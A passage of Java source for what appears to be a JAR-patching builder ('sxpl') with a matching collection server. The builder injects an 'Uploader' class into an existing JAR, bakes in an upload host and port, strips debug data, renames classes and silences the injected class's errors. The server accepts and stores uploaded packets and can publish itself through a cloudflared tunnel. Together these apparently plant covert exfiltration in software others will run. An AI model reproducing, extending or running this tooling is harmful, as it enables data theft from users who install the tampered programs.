            protected ClassLoader getClassLoader() {
                return Main.class.getClassLoader();
            }

            @Override
            protected String getCommonSuperClass(String type1, String type2) {
                try {
                    return super.getCommonSuperClass(type1, type2);
                } catch (Throwable e) {
                    return "java/lang/Object";
                }
            }
        };
    }

    private static byte[] buildJnaBlob() {
        try {
            Class<?> nativeClass = Class.forName("com.sun.jna.Native");
            File loc = new File(nativeClass.getProtectionDomain().getCodeSource().getLocation().toURI());
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            ZipOutputStream zos = new ZipOutputStream(bos);
            int count = 0;
            if (loc.isFile()) {
                ZipFile zf = new ZipFile(loc);
                try {
                    Enumeration<? extends ZipEntry> en = zf.entries();
                    while (en.hasMoreElements()) {
                        ZipEntry e = en.nextElement();
                        String n = e.getName();
                        if (!e.isDirectory() && n.startsWith("com/sun/jna/")) {
                            zos.putNextEntry(new ZipEntry(n));
                            zos.write(readAll(zf.getInputStream(e)));
                            zos.closeEntry();
                            count++;
                        }
                    }
                } finally {
                    zf.close();
                }
            } else {
                count = addJnaDir(new File(loc, "com/sun/jna"), new File(loc, "com/sun/jna").getAbsolutePath().length(), zos);
            }
            zos.close();
            log("Packed JNA for the main class (" + count + " entries, " + bos.size() + " bytes).");
            return bos.toByteArray();
        } catch (Throwable e) {
            log("Warning: could not pack JNA for the main class: " + e);
            return null;
        }
    }

    private static int addJnaDir(File root, int baseLen, ZipOutputStream zos) throws IOException {
        int count = 0;
        File[] files = root.listFiles();
        if (files == null) {
            return 0;
        }
        for (File f : files) {
            if (f.isDirectory()) {
                count += addJnaDir(f, baseLen, zos);
            } else {
                String path = f.getAbsolutePath().substring(baseLen + 1).replace('\\', '/');
                zos.putNextEntry(new ZipEntry("com/sun/jna/" + path));
                FileInputStream in = new FileInputStream(f);
                try {
                    zos.write(readAll(in));
                } finally {
                    in.close();
                }
                zos.closeEntry();
                count++;
            }
        }
        return count;
    }

    private static String mainClass(byte[] manifest) {
        String value = null;
        boolean reading = false;
        for (String line : new String(manifest, StandardCharsets.UTF_8).split("\r\n|\r|\n")) {
            if (line.startsWith(" ")) {
                if (reading) {
                    value = value + line.substring(1);
                }
                continue;
            }
            reading = false;
            int cut = line.indexOf(':');
            if (cut > 0 && line.substring(0, cut).trim().equalsIgnoreCase("Main-Class")) {
                value = line.substring(cut + 1).trim();
                reading = true;
            }
        }
        return value == null || value.isEmpty() ? null : value;
    }

    private static boolean delegatesToThis(String owner, MethodNode m) {
        for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
            if (!(insn instanceof MethodInsnNode)) {
                continue;
            }
            MethodInsnNode mi = (MethodInsnNode) insn;
            if (mi.getOpcode() != Opcodes.INVOKESPECIAL || !mi.name.equals("<init>")) {
                continue;
            }
            return mi.owner.equals(owner);
        }
        return false;
    }

    private static boolean callsLoad(MethodNode m, String reporter) {
        for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
            if (!(insn instanceof MethodInsnNode)) {
                continue;
            }
            MethodInsnNode mi = (MethodInsnNode) insn;
            if (mi.getOpcode() == Opcodes.INVOKESTATIC && mi.owner.equals(reporter) && mi.name.equals("load") && mi.desc.equals(REPORT_DESC)) {
                return true;
            }
        }
        return false;
    }

    private static void strip(ClassNode node) {
        node.sourceFile = null;
        node.sourceDebug = null;
        for (MethodNode m : node.methods) {
            m.localVariables = null;
            m.parameters = null;
            m.visibleLocalVariableAnnotations = null;
            m.invisibleLocalVariableAnnotations = null;
        }
    }

    private static boolean bake(ClassNode node, String owner) {
        String tcpAddr = null;
        Integer tcpPort = null;
        String httpAddr = null;
        if (TCP_SERVER != null && TCP_SERVER.length > 0) {
            String first = TCP_SERVER[0];
            int cut = first.lastIndexOf(':');
            if (cut > 0) {
                tcpAddr = first.substring(0, cut);
                int port = parseInt(first.substring(cut + 1), 0);
                if (port > 0) {
                    tcpPort = Integer.valueOf(port);
                }
            } else {
                tcpAddr = first;
            }
        }
        if (HTTP_SERVER != null && HTTP_SERVER.length > 0) {
            httpAddr = HTTP_SERVER[0];
        }
        if (tcpAddr == null && tcpPort == null && httpAddr == null) {
            log("No upload endpoint set, pass --tcp=host:port or --http=http://...");
            return false;
        }
        boolean tcpSet = tcpAddr != null;
        boolean httpSet = httpAddr != null;
        for (MethodNode m : node.methods) {
            if (m.instructions == null) {
                continue;
            }
            AbstractInsnNode insn = m.instructions.getFirst();
            while (insn != null) {
                AbstractInsnNode next = insn.getNext();
                if (insn instanceof LdcInsnNode) {
                    Object cst = ((LdcInsnNode) insn).cst;
                    if ("TCP_ADDR:6767".equals(cst)) {
                        m.instructions.set(insn, new LdcInsnNode(tcpSet ? tcpAddr + ":" + (tcpPort != null ? tcpPort.intValue() : 6767) : ""));
                    } else if ("HTTP_ADDR".equals(cst)) {
                        m.instructions.set(insn, new LdcInsnNode(httpSet ? httpAddr : ""));
                    }
                }
                insn = next;
            }
        }
        log("Baked TCP " + (tcpAddr == null ? "(none)" : tcpAddr + (tcpPort != null ? ":" + tcpPort : "")) + " and HTTP " + (httpAddr == null ? "(none)" : httpAddr) + ".");
        return true;
    }

    private static void handleTestMode(ClassNode node, boolean on) {
        boolean found = false;
        for (MethodNode m : node.methods) {
            if (m.instructions == null) {
                continue;
            }
            AbstractInsnNode insn = m.instructions.getFirst();
            while (insn != null) {
                AbstractInsnNode next = insn.getNext();
                if (insn instanceof MethodInsnNode) {
                    MethodInsnNode mi = (MethodInsnNode) insn;
                    if (mi.getOpcode() == Opcodes.INVOKESTATIC && mi.owner.equals(node.name) && mi.name.equals("onError") && mi.desc.equals("(Ljava/lang/Throwable;)V")) {
                        found = true;
                        if (on) {
                            m.instructions.set(insn, new MethodInsnNode(Opcodes.INVOKEVIRTUAL, "java/lang/Throwable", "printStackTrace", "()V", false));
                        } else {
                            AbstractInsnNode load = insn.getPrevious();
                            if (load != null && load.getOpcode() == Opcodes.ALOAD) {
                                m.instructions.remove(load);
                            }
                            m.instructions.remove(insn);
                        }
                    }
                }
                insn = next;
            }
        }
        removePlaceholder(node, "onError", "(Ljava/lang/Throwable;)V");
        if (!found) {
            log("Warning: no onError() call was found in Uploader.");
        } else if (on) {
            log("Test mode is on: errors caught in the injected class will be printed.");
        }
    }

    private static void writeJar(Map<String, byte[]> replaced, Map<String, byte[]> injected) throws IOException {
        File parent = OUT_JAR.getAbsoluteFile().getParentFile();
        if (parent != null) {
            parent.mkdirs();
        }
        File tmp = File.createTempFile("sxpl-", ".jar", parent);
        ZipFile zip = new ZipFile(IN_JAR);
        try {
            try (ZipOutputStream zos = new ZipOutputStream(new BufferedOutputStream(new FileOutputStream(tmp)))) {
                Enumeration<? extends ZipEntry> entries = zip.entries();
                while (entries.hasMoreElements()) {
                    ZipEntry entry = entries.nextElement();
                    String name = entry.getName();
                    if (injected.containsKey(name)) {
                        continue;
                    }
                    ZipEntry copy = new ZipEntry(name);
                    if (entry.getTime() > 0) {
                        copy.setTime(entry.getTime());
                    }
                    zos.putNextEntry(copy);
                    if (!entry.isDirectory()) {
                        byte[] data = replaced.get(name);
                        if (data == null) {
                            data = readAll(zip.getInputStream(entry));
                        }
                        zos.write(data);
                    }
                    zos.closeEntry();
                }
                for (Map.Entry<String, byte[]> inj : injected.entrySet()) {
                    zos.putNextEntry(new ZipEntry(inj.getKey()));
                    zos.write(inj.getValue());
                    zos.closeEntry();
                }
            }
        } finally {
            zip.close();
        }
        Files.move(tmp.toPath(), OUT_JAR.toPath(), StandardCopyOption.REPLACE_EXISTING);
    }

    private static void rename(ClassNode node, Map<String, String> names) {
        node.name = mapType(node.name, names);
        node.superName = mapType(node.superName, names);
        if (node.interfaces != null) {
            for (int i = 0; i < node.interfaces.size(); i++) {
                node.interfaces.set(i, mapType(node.interfaces.get(i), names));
            }
        }
        if (node.signature != null) {
            node.signature = mapDesc(node.signature, names);
        }
        if (node.outerClass != null) {
            node.outerClass = mapType(node.outerClass, names);
        }
        if (node.outerMethodDesc != null) {
            node.outerMethodDesc = mapDesc(node.outerMethodDesc, names);
        }
        if (node.nestHostClass != null) {
            node.nestHostClass = mapType(node.nestHostClass, names);
        }
        if (node.nestMembers != null) {
            for (int i = 0; i < node.nestMembers.size(); i++) {
                node.nestMembers.set(i, mapType(node.nestMembers.get(i), names));
            }
        }
        if (node.permittedSubclasses != null) {
            for (int i = 0; i < node.permittedSubclasses.size(); i++) {
                node.permittedSubclasses.set(i, mapType(node.permittedSubclasses.get(i), names));
            }
        }
        if (node.innerClasses != null) {
            for (InnerClassNode ic : node.innerClasses) {
                ic.name = mapType(ic.name, names);
                if (ic.outerName != null) {
                    ic.outerName = mapType(ic.outerName, names);
                }
            }
        }
        mapAnnotations(node.visibleAnnotations, names);
        mapAnnotations(node.invisibleAnnotations, names);
        for (FieldNode f : node.fields) {
            f.desc = mapDesc(f.desc, names);
            if (f.signature != null) {
                f.signature = mapDesc(f.signature, names);
            }
            if (f.value instanceof Type) {
                f.value = Type.getType(mapDesc(((Type) f.value).getDescriptor(), names));
            }
            mapAnnotations(f.visibleAnnotations, names);
            mapAnnotations(f.invisibleAnnotations, names);
        }
        for (MethodNode m : node.methods) {
            m.desc = mapDesc(m.desc, names);
            if (m.signature != null) {
                m.signature = mapDesc(m.signature, names);
            }
            if (m.exceptions != null) {
                for (int i = 0; i < m.exceptions.size(); i++) {
                    m.exceptions.set(i, mapType(m.exceptions.get(i), names));
                }
            }
            if (m.localVariables != null) {
                for (LocalVariableNode lv : m.localVariables) {
                    lv.desc = mapDesc(lv.desc, names);
                    if (lv.signature != null) {
                        lv.signature = mapDesc(lv.signature, names);
                    }
                }
            }
            if (m.tryCatchBlocks != null) {
                for (TryCatchBlockNode t : m.tryCatchBlocks) {
                    if (t.type != null) {
                        t.type = mapType(t.type, names);
                    }
                }
            }
            mapAnnotations(m.visibleAnnotations, names);
            mapAnnotations(m.invisibleAnnotations, names);
            mapAnnotations(m.visibleLocalVariableAnnotations, names);
            mapAnnotations(m.invisibleLocalVariableAnnotations, names);
            if (m.visibleParameterAnnotations != null) {
                for (List<AnnotationNode> list : m.visibleParameterAnnotations) {
                    mapAnnotations(list, names);
                }
            }
            if (m.invisibleParameterAnnotations != null) {
                for (List<AnnotationNode> list : m.invisibleParameterAnnotations) {
                    mapAnnotations(list, names);
                }
            }
            if (m.instructions == null) {
                continue;
            }
            for (AbstractInsnNode insn = m.instructions.getFirst(); insn != null; insn = insn.getNext()) {
                if (insn instanceof FieldInsnNode) {
                    FieldInsnNode n = (FieldInsnNode) insn;
                    n.owner = mapTypeOrDesc(n.owner, names);
                    n.desc = mapDesc(n.desc, names);
                } else if (insn instanceof MethodInsnNode) {
                    MethodInsnNode n = (MethodInsnNode) insn;
                    n.owner = mapTypeOrDesc(n.owner, names);
                    n.desc = mapDesc(n.desc, names);
                } else if (insn instanceof TypeInsnNode) {
                    TypeInsnNode n = (TypeInsnNode) insn;
                    n.desc = mapTypeOrDesc(n.desc, names);
                } else if (insn instanceof LdcInsnNode) {
                    LdcInsnNode n = (LdcInsnNode) insn;
                    n.cst = mapConst(n.cst, names);
                } else if (insn instanceof InvokeDynamicInsnNode) {
                    InvokeDynamicInsnNode n = (InvokeDynamicInsnNode) insn;
                    n.desc = mapDesc(n.desc, names);
                    n.bsm = mapHandle(n.bsm, names);
                    for (int i = 0; i < n.bsmArgs.length; i++) {
                        n.bsmArgs[i] = mapConst(n.bsmArgs[i], names);
                    }
                } else if (insn instanceof MultiANewArrayInsnNode) {
                    MultiANewArrayInsnNode n = (MultiANewArrayInsnNode) insn;
                    n.desc = mapDesc(n.desc, names);
                } else if (insn instanceof FrameNode) {
                    FrameNode f = (FrameNode) insn;
                    if (f.local != null) {
                        for (int i = 0; i < f.local.size(); i++) {
                            f.local.set(i, mapFrame(f.local.get(i), names));
                        }
                    }
                    if (f.stack != null) {
                        for (int i = 0; i < f.stack.size(); i++) {
                            f.stack.set(i, mapFrame(f.stack.get(i), names));
                        }
                    }
                }
            }
        }
    }

    private static void mapAnnotations(List<? extends AnnotationNode> list, Map<String, String> names) {
        if (list == null) {
            return;
        }
        for (AnnotationNode an : list) {
            an.desc = mapDesc(an.desc, names);
            mapAnnotationValues(an.values, names);
        }
    }

    @SuppressWarnings("unchecked")
    private static void mapAnnotationValues(List<Object> values, Map<String, String> names) {
        if (values == null) {
            return;
        }
        for (int i = 0; i < values.size(); i++) {
            Object v = values.get(i);
            if (v instanceof Type) {
                values.set(i, mapConst(v, names));
            } else if (v instanceof AnnotationNode) {
                AnnotationNode an = (AnnotationNode) v;
                an.desc = mapDesc(an.desc, names);
                mapAnnotationValues(an.values, names);
            } else if (v instanceof List) {
                mapAnnotationValues((List<Object>) v, names);
            }
        }
    }

    private static Object mapConst(Object cst, Map<String, String> names) {
        if (cst instanceof Type) {
            Type type = (Type) cst;
            if (type.getSort() == Type.METHOD) {
                return Type.getMethodType(mapDesc(type.getDescriptor(), names));
            }
            if (type.getSort() == Type.OBJECT || type.getSort() == Type.ARRAY) {
                return Type.getType(mapDesc(type.getDescriptor(), names));
            }
            return type;
        }
        if (cst instanceof Handle) {
            return mapHandle((Handle) cst, names);
        }
        return cst;
    }

    private static Handle mapHandle(Handle handle, Map<String, String> names) {
        return new Handle(handle.getTag(), mapTypeOrDesc(handle.getOwner(), names), handle.getName(), mapDesc(handle.getDesc(), names), handle.isInterface());
    }

    private static Object mapFrame(Object value, Map<String, String> names) {
        return value instanceof String ? mapTypeOrDesc((String) value, names) : value;
    }

    private static String mapTypeOrDesc(String name, Map<String, String> names) {
        if (name == null) {
            return null;
        }
        return name.startsWith("[") ? mapDesc(name, names) : mapType(name, names);
    }

    private static String mapType(String internal, Map<String, String> names) {
        if (internal == null) {
            return null;
        }
        String to = names.get(internal);
        return to != null ? to : internal;
    }

    private static String mapDesc(String desc, Map<String, String> names) {
        if (desc == null || desc.indexOf('L') < 0) {
            return desc;
        }
        StringBuilder sb = new StringBuilder(desc.length());
        int i = 0;
        while (i < desc.length()) {
            char c = desc.charAt(i);
            if (c != 'L') {
                sb.append(c);
                i++;
                continue;
            }
            int end = desc.indexOf(';', i);
            if (end < 0) {
                sb.append(desc, i, desc.length());
                break;
            }
            sb.append('L').append(mapType(desc.substring(i + 1, end), names)).append(';');
            i = end + 1;
        }
        return sb.toString();
    }

    private static String[] parseList(String value) {
        if (value == null || value.isEmpty()) {
            return new String[0];
        }
        String[] raw = value.split(";", -1);
        List<String> list = new ArrayList<>(raw.length);
        for (String s : raw) {
            String t = s.trim();
            if (!t.isEmpty()) {
                list.add(t);
            }
        }
        return list.toArray(new String[0]);
    }

    private static void serve() throws Exception {
        if (!startServers()) {
            return;
        }
        while (SERVING) {
            Thread.sleep(200);
        }
    }

    public static boolean startServer(String spec, File data, int indent, boolean sort, boolean ascii) {
        return startServer(spec, data, indent, sort, ascii, false);
    }

    public static synchronized boolean startServer(String spec, File data, int indent, boolean sort, boolean ascii, boolean cloudflared) {
        if (SERVING) {
            stopServer();
        }
        DATA = data != null ? data : new File("data");
        JSON_INDENT = indent;
        JSON_SORT = sort;
        JSON_ASCII = ascii;
        CLOUDFLARED = cloudflared;
        configureServer(spec);
        try {
            return startServers();
        } catch (Exception e) {
            log("Listen failed: " + e);
            stopServer();
            return false;
        }
    }

    public static synchronized void stopServer() {
        stopTunnel();
        for (ServerSocket server : SERVERS) {
            try {
                server.close();
            } catch (Exception ignored) {
            }
        }
        SERVERS.clear();
        SERVING = false;
    }

    public static boolean isServing() {
        return SERVING;
    }

    private static void configureServer(String spec) {
        TCP_PORTS.clear();
        HTTP_PORTS.clear();
        if (!blank(spec)) {
            parseServerSpec(Arrays.asList(parseList(spec)));
        }
        if (TCP_PORTS.isEmpty() && HTTP_PORTS.isEmpty()) {
            TCP_PORTS.add(TCP_DEFAULT);
            HTTP_PORTS.add(HTTP_DEFAULT);
        }
        if (CLOUDFLARED && HTTP_PORTS.isEmpty()) {
            HTTP_PORTS.add(HTTP_DEFAULT);
        }
    }

    private static boolean startServers() throws IOException {
        DATA.mkdirs();
        log("Saving to " + DATA.getAbsolutePath() + ".");
        log("JSON format: indent=" + (JSON_INDENT < 0 ? "None" : String.valueOf(JSON_INDENT)) + ", sort=" + (JSON_SORT ? "True" : "False") + ", ascii=" + (JSON_ASCII ? "True" : "False") + ".");
        List<ServerSocket> opened = new ArrayList<>();
        try {
            for (int port : HTTP_PORTS) {
                ServerSocket ss = listen(port);
                opened.add(ss);
                log("HTTP listening on 0.0.0.0:" + port + ".");
                start("http-" + port, () -> httpLoop(ss));
            }
            for (int port : TCP_PORTS) {
                ServerSocket ss = listen(port);
                opened.add(ss);
                log("TCP listening on 0.0.0.0:" + port + ".");
                start("tcp-" + port, () -> tcpLoop(ss));
            }
        } catch (IOException e) {
            for (ServerSocket done : opened) {
                try {
                    done.close();
                } catch (Exception ignored) {
                }
            }
            throw e;
        }
        if (opened.isEmpty()) {
            log("No port to listen.");
            return false;
        }
        if (CLOUDFLARED && !HTTP_PORTS.isEmpty() && !startTunnel(HTTP_PORTS.get(0))) {
            for (ServerSocket done : opened) {
                try {
                    done.close();
                } catch (Exception ignored) {
                }
            }
            if (!Thread.currentThread().isInterrupted()) {
                log("Cloudflared could not start, the server was not started.");
            }
            return false;
        }
        SERVERS.addAll(opened);
        SERVING = true;
        return true;
    }

    public static String tunnelPublicUrl() {
        return TUNNEL_URL;
    }

    private static boolean startTunnel(int httpPort) {
        try {
            byte[] bin = resource(CLOUDFLARED_RESOURCE);
            if (bin == null || bin.length == 0) {
                log("Warning: " + CLOUDFLARED_RESOURCE + " was not found in this jar, cloudflared is skipped.");
                return false;
            }
            File cacheDir = new File(System.getProperty("java.io.tmpdir", "."), "sxpl");
            cacheDir.mkdirs();
            File exe = new File(cacheDir, "cloudflared.exe");
            try (OutputStream out = new FileOutputStream(exe)) {
                out.write(bin);
            } catch (java.io.FileNotFoundException e) {
                notice("Cloudflared failed: the cached cloudflared.exe is in use by another process. Please end the running cloudflared process, then start the server again.");
                return false;
            }
            TUNNEL_EXE = exe;
            TUNNEL_URL = null;
            TUNNEL_READY = false;
            long deadline = System.currentTimeMillis() + 180000L;
            int round = 0;
            int rateLimited = 0;
            String why = "";
            while (round < 6 && System.currentTimeMillis() < deadline) {
                round++;
                if (round > 1) {
                    log("Retrying cloudflared (attempt " + round + ")...");
                }
                TUNNEL_URL = null;
                TUNNEL_READY = false;
                TUNNEL_LAST = "";
                TUNNEL_RATE_LIMITED = false;
                Process process;
                try {
                    ProcessBuilder builder = new ProcessBuilder(exe.getAbsolutePath(), "tunnel", "--url", "http://127.0.0.1:" + httpPort, "--no-autoupdate");
                    builder.redirectErrorStream(true);
                    process = builder.start();
                } catch (Throwable e) {
                    why = String.valueOf(e);
                    log("Cloudflared failed to start: " + e);
                    TUNNEL = null;
                    if (!sleepBeforeRetry(2000L, deadline)) {
                        break;
                    }
                    continue;
                }
                TUNNEL = process;
                log("Cloudflared is starting a tunnel to http://127.0.0.1:" + httpPort + " (attempt " + round + "). Temporary public addresses are slow and often time out from mainland China.");
                final Process p = process;
                Thread reader = new Thread(() -> {
                    try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), StandardCharsets.UTF_8))) {
                        String line;
                        while ((line = br.readLine()) != null) {
                            TUNNEL_LAST = line;
                            if (line.contains("status 429") || line.contains("429 Too Many")) {
                                TUNNEL_RATE_LIMITED = true;
                            }
                            if (line.contains("ERR") || line.toLowerCase(Locale.ROOT).contains("error") || line.contains("failed")) {
                                log("Cloudflared: " + line);
                            }
                            String found = tunnelUrl(line);
                            if (found != null && TUNNEL_URL == null) {
                                TUNNEL_URL = found;
                                log("Cloudflared public URL: " + found);
                                startTunnelProbe(found);
                            }
                        }
                    } catch (Exception ignored) {
                    }
                    if (TUNNEL == p) {
                        log("Cloudflared tunnel stopped.");
                    }
                }, "sxpl-cloudflared");
                reader.setDaemon(true);
                reader.start();
                boolean interrupted = false;
                while (!TUNNEL_READY && System.currentTimeMillis() < deadline) {
                    if (!p.isAlive()) {
                        break;
                    }
                    try {
                        Thread.sleep(250L);
                    } catch (InterruptedException e) {
                        interrupted = true;
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
                if (TUNNEL_READY) {
                    log("Cloudflared tunnel is ready.");
                    return true;
                }
                if (interrupted) {
                    log("Cloudflared tunnel wait was cancelled, the server was not started.");
                    stopTunnel();
                    return false;
                }
                if (p.isAlive()) {
                    log("Cloudflared tunnel did not become reachable before the timeout.");
                    break;
                }
                why = "exit code " + p.exitValue() + (TUNNEL_LAST.isEmpty() ? "" : " (" + TUNNEL_LAST + ")");
                log("Cloudflared exited before the tunnel was ready: " + why);
                TUNNEL = null;
                TUNNEL_URL = null;
                TUNNEL_READY = false;
                long backoff = Math.min(5000L, 1000L * round);
                if (TUNNEL_RATE_LIMITED) {
                    rateLimited++;
                    if (rateLimited >= 2) {
                        log("Cloudflare is still rate limiting quick tunnel creation (HTTP 429). Wait a few minutes and start the server again, or use a direct TCP/HTTP address instead.");
                        break;
                    }
                    backoff = 30000L;
                    log("Cloudflare is rate limiting quick tunnel creation (HTTP 429). This limit is on Cloudflare's side; waiting 30 seconds before one more attempt. You can also use a direct TCP/HTTP address instead.");
                }
                if (!sleepBeforeRetry(backoff, deadline)) {
                    break;
                }
            }
            if (Thread.currentThread().isInterrupted()) {
                log("Cloudflared tunnel wait was cancelled, the server was not started.");
            } else {
                log("Cloudflared tunnel did not become reachable, the server was not started."
                        + (why.isEmpty() ? "" : " Last failure: " + why + "."));
            }
            stopTunnel();
            return false;
        } catch (Throwable e) {
            log("Cloudflared failed: " + e);
            stopTunnel();
            return false;
        }
    }

    private static boolean sleepBeforeRetry(long waitMs, long deadline) {
        long end = Math.min(System.currentTimeMillis() + waitMs, deadline);
        while (System.currentTimeMillis() < end) {
            try {
                Thread.sleep(Math.min(250L, Math.max(1L, end - System.currentTimeMillis())));
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return false;
            }
        }
        return System.currentTimeMillis() < deadline && !Thread.currentThread().isInterrupted();
    }

    private static String tunnelUrl(String line) {
        int start = line.indexOf("https://");
        while (start >= 0) {
            int end = start + 8;
            while (end < line.length()) {
                char c = line.charAt(end);
                if (Character.isWhitespace(c) || c == ')' || c == '"' || c == '\'') {
                    break;
                }
                end++;
            }
            String url = line.substring(start, end);
            if (url.contains(".trycloudflare.com")) {
                return url;
            }
            start = line.indexOf("https://", start + 8);
        }
        return null;
    }

    private static void startTunnelProbe(String base) {
        Thread probe = new Thread(() -> {
            int attempt = 0;
            while (base.equals(TUNNEL_URL) && TUNNEL != null) {
                attempt++;
                HttpURLConnection conn = null;
                try {
                    conn = (HttpURLConnection) new URL(base + "/").openConnection();
                    conn.setConnectTimeout(4000);
                    conn.setReadTimeout(8000);
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setRequestProperty("Content-Type", "text/plain");
                    try (OutputStream os = conn.getOutputStream()) {
                        os.write("PING".getBytes(StandardCharsets.UTF_8));
                    }
                    int code = conn.getResponseCode();
                    if (!base.equals(TUNNEL_URL)) {
                        return;
                    }
                    if (code / 100 == 2) {
                        TUNNEL_READY = true;
                        log("Cloudflared tunnel is reachable (attempt " + attempt + ", HTTP " + code + ").");
                        return;
                    }
                    log("Tunnel probe attempt " + attempt + " got HTTP " + code + ".");
                } catch (Exception e) {
                    if (base.equals(TUNNEL_URL)) {
                        log("Tunnel probe attempt " + attempt + " failed: " + e);
                    }
                } finally {
                    if (conn != null) {
                        conn.disconnect();
                    }
                }
                try {
                    Thread.sleep(3000L);
                } catch (InterruptedException e) {
                    return;
                }
            }
        }, "sxpl-tunnel-probe");
        probe.setDaemon(true);
        probe.start();
    }

    private static void stopTunnel() {
        Process process = TUNNEL;
        TUNNEL = null;
        TUNNEL_URL = null;
        TUNNEL_READY = false;
        if (process != null) {
            try {
                if (process.isAlive()) {
                    process.destroyForcibly();
                }
                process.waitFor(2, TimeUnit.SECONDS);
            } catch (Exception ignored) {
            }
        }
        File exe = TUNNEL_EXE;
        TUNNEL_EXE = null;
        if (exe != null && exe.exists()) {
            for (int i = 0; i < 10; i++) {
                if (!exe.exists() || exe.delete()) {
                    break;
                }
                try {
                    Thread.sleep(100L);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    private static ServerSocket listen(int port) throws IOException {
        ServerSocket server = new ServerSocket();
        server.setReuseAddress(true);
        server.bind(new InetSocketAddress("0.0.0.0", port), 100);
        return server;
    }

    private static void start(String name, Runnable body) {
        Thread t = new Thread(body, name);
        t.setDaemon(true);
        t.start();
    }

    private static void tcpLoop(ServerSocket server) {
        while (!server.isClosed()) {
            try {
                Socket conn = server.accept();
                start("tcp-client", () -> tcpClient(conn));
            } catch (Exception e) {
                if (!server.isClosed()) {
                    log("TCP error: " + e);
                }
            }
        }
    }

    private static void tcpClient(Socket conn) {
        String who = conn.getInetAddress().getHostAddress() + ":" + conn.getPort();
        try (Socket c = conn) {
            DataInputStream in = new DataInputStream(new BufferedInputStream(c.getInputStream(), 8192));
            int size = in.readInt();
            if (size <= 0 || size > MAX_PACKET) {
                throw new IOException("bad size " + size);
            }
            byte[] body = new byte[size];
            in.readFully(body);
            store(body, who);
        } catch (Exception e) {
            log("TCP error from " + who + ": " + e);
        }
    }

    private static void httpLoop(ServerSocket server) {
        while (!server.isClosed()) {
            try {
                Socket conn = server.accept();
                start("http-client", () -> httpClient(conn));
            } catch (Exception e) {
                if (!server.isClosed()) {
                    log("HTTP error: " + e);
                }
            }
        }
    }

    private static void httpClient(Socket conn) {
        String who = conn.getInetAddress().getHostAddress() + ":" + conn.getPort();
        try (Socket c = conn) {
            c.setSoTimeout(15000);
            InputStream in = new BufferedInputStream(c.getInputStream(), 8192);
            String head = readHead(in);
            if (head == null) {
                return;
            }
            String[] lines = head.split("\r\n");
            String method = lines.length > 0 ? lines[0].trim().split(" ")[0] : "";
            String cf = null, expect = null, encoding = null;
            long length = 0;
            for (int i = 1; i < lines.length; i++) {
                int p = lines[i].indexOf(':');
                if (p <= 0) {
                    continue;
                }
                String key = lines[i].substring(0, p).trim().toLowerCase(Locale.ROOT);
                String value = lines[i].substring(p + 1).trim();
                if (key.equals("cf-connecting-ip")) {
                    cf = value;
                } else if (key.equals("x-forwarded-for") && cf == null) {
                    cf = value;
                } else if (key.equals("content-length")) {
                    length = parseLong(value, 0);
                } else if (key.equals("expect")) {
                    expect = value;
                } else if (key.equals("transfer-encoding")) {
                    encoding = value.toLowerCase(Locale.ROOT);
                }
            }
            if (cf != null) {
                who = who + " cf:" + cf;
            }
            try {
                if (expect != null && expect.toLowerCase(Locale.ROOT).contains("100-continue")) {
                    OutputStream out = c.getOutputStream();
                    out.write("HTTP/1.1 100 Continue\r\n\r\n".getBytes(StandardCharsets.ISO_8859_1));
                    out.flush();
                }
                if (method.equalsIgnoreCase("POST")) {
                    byte[] body = encoding != null && encoding.contains("chunked") ? readChunked(in) : readExactly(in, length);
                    store(body, who);
                }
                respond(c, 200, "ok");
            } catch (Exception e) {
                log(who + " " + e);
                try {
                    respond(c, 500, "");
                } catch (Exception ignored) {
                }
            }
        } catch (Exception e) {
            log("HTTP error from " + who + ": " + e);
        }
    }

    private static long parseLong(String value, long fallback) {
        try {
            return Long.parseLong(value.trim());
        } catch (Exception e) {
            return fallback;
        }
    }

    private static String readHead(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        int state = 0;
        while (out.size() < MAX_HEAD) {
            int b = in.read();
            if (b < 0) {
                break;
            }
            out.write(b);
            if ((state == 0 || state == 2) && b == '\r') {
                state++;
            } else if ((state == 1 || state == 3) && b == '\n') {
                state++;
            } else {
                state = 0;
            }
            if (state == 4) {
                break;
            }
        }
        if (out.size() == 0) {
            return null;
        }
        return new String(out.toByteArray(), StandardCharsets.ISO_8859_1);
    }

    private static byte[] readExactly(InputStream in, long size) throws IOException {
        if (size < 0 || size > MAX_PACKET) {
            throw new IOException("bad size " + size);
        }
        byte[] buf = new byte[(int) size];
        int done = 0;
        while (done < buf.length) {
            int n = in.read(buf, done, buf.length - done);
            if (n < 0) {
                throw new IOException("connection closed");
            }
            done += n;
        }
        return buf;
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) {
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static byte[] readChunked(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        for (;;) {
            String line = readLine(in);
            if (line == null) {
                throw new IOException("chunked: connection closed");
            }
            int semi = line.indexOf(';');
            String hex = (semi >= 0 ? line.substring(0, semi) : line).trim();
            int size;
            try {
                size = Integer.parseInt(hex, 16);
            } catch (Exception e) {
                throw new IOException("chunked: bad size " + line);
            }
            if (size == 0) {
                for (String tail = readLine(in); tail != null && !tail.isEmpty(); tail = readLine(in)) {
                }
                return out.toByteArray();
            }
            byte[] chunk = readExactly(in, size);
            out.write(chunk, 0, chunk.length);
            readLine(in);
        }
    }

    private static String readLine(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        int b;
        while ((b = in.read()) >= 0) {
            if (b == '\n') {
                break;
            }
            out.write(b);
        }
        if (b < 0 && out.size() == 0) {
            return null;
        }
        String line = new String(out.toByteArray(), StandardCharsets.ISO_8859_1);
        return line.endsWith("\r") ? line.substring(0, line.length() - 1) : line;
    }

    private static void respond(Socket c, int code, String text) throws IOException {
        byte[] body = text.getBytes(StandardCharsets.UTF_8);
        StringBuilder sb = new StringBuilder();
